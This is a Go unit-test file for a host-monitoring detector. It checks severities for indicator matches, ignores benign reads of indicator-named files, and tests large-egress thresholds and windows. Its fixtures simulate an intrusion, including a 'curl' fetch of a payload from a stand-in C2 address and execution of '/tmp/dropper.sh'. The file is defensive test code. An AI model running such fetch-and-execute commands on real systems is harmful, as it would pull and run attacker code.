package detect

import (
	"fmt"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

func TestIndicatorTrafficSeverities(t *testing.T) {
	hash := fmt.Sprintf("bb%062d", 0)
	b := newTB(t)
	ioc(b, "ip", "203.0.113.9", "c2")
	ioc(b, "ip", "198.51.100.7", "scanner")
	ioc(b, "domain", "pool.example.net", "pool")
	ioc(b, "sha256", hash, "dropper")
	ioc(b, "filename", "dropper.sh", "dropper")
	ioc(b, "url", "http://203.0.113.9/a", "payload")
	b.add(h(30), event.NetConn, event.Event{DstIP: "203.0.113.9"})
	b.add(h(30), event.NetConn, event.Event{SrcIP: "198.51.100.7", DstIP: "10.0.0.11", Attrs: kv{"direction": "in"}})
	b.add(h(31), event.DNSQuery, event.Event{Domain: "pool.example.net"})
	b.add(h(31), event.DNSQuery, event.Event{Domain: "x.example.org", Answers: []string{"203.0.113.9"}})
	b.add(h(32), event.FileCreate, event.Event{Path: "/tmp/x", Attrs: kv{"sha256": hash}})
	b.add(h(32), event.FileCreate, event.Event{Path: "/tmp/dropper.sh"})
	b.add(h(33), event.Exec, event.Event{PID: 5, Exe: "/usr/bin/curl", Cmd: "curl http://203.0.113.9/a"})
	b.add(h(33), event.Exec, event.Event{PID: 6, Exe: "/tmp/dropper.sh", Cmd: "/tmp/dropper.sh"})
	want := map[string]Severity{
		"connection to": High, "connection from": Medium, "lookup of": High, "lookup resolving to": High,
		"file with the hash": High, "file named": Medium, "command using": High, "program named": Medium,
	}
	got := map[string]Severity{}
	for _, f := range only(b.run(), "indicator-traffic") {
		for what := range want {
			if len(f.Summary) >= len(what) && f.Summary[:len(what)] == what {
				got[what] = f.Severity
			}
		}
	}
	for what, sev := range want {
		if got[what] != sev {
			t.Errorf("%s: %v, want %v", what, got[what], sev)
		}
	}
}

func TestReadingAFileWithAnIndicatorNameIsNotACompromise(t *testing.T) {
	b := newTB(t)
	ioc(b, "filename", "dropper.sh", "dropper")
	b.add(h(30), event.FileRead, event.Event{PID: 1, Exe: "/bin/cat", Path: "/tmp/dropper.sh"})
	none(t, b.run(), "indicator-traffic")
}

func TestEgressBoundariesAndWindows(t *testing.T) {
	send := func(b *tb, at time.Duration, mib int64) {
		b.add(at, event.NetConn, event.Event{DstIP: "203.0.113.50", BytesOut: mib << 20, Attrs: kv{"direction": "out"}})
	}
	b := newTB(t)
	send(b, h(30), 40)
	none(t, b.run(), "large-egress")
	b = newTB(t)
	send(b, h(30), 50)
	one(t, b.run(), "large-egress")
	// Two equal bursts far apart: the first is the one reported.
	b = newTB(t)
	send(b, h(30), 30)
	send(b, h(30)+m(10), 30)
	send(b, h(40), 30)
	send(b, h(40)+m(10), 30)
	f := one(t, b.run(), "large-egress")
	if f.First != t0.Add(h(30)) || f.Count != 2 {
		t.Fatalf("%+v", f)
	}
	// A destination missing from an event gives nothing to count.
	b = newTB(t)
	b.add(h(30), event.NetConn, event.Event{BytesOut: 500 << 20})
	none(t, b.run(), "large-egress")
	// Events out of order in time are still summed by when they happened.
	b = newTB(t)
	send(b, h(30)+m(20), 30)
	send(b, h(30), 30)
	if f := one(t, b.run(), "large-egress"); f.First != t0.Add(h(30)) {
		t.Fatalf("%+v", f)
	}
}
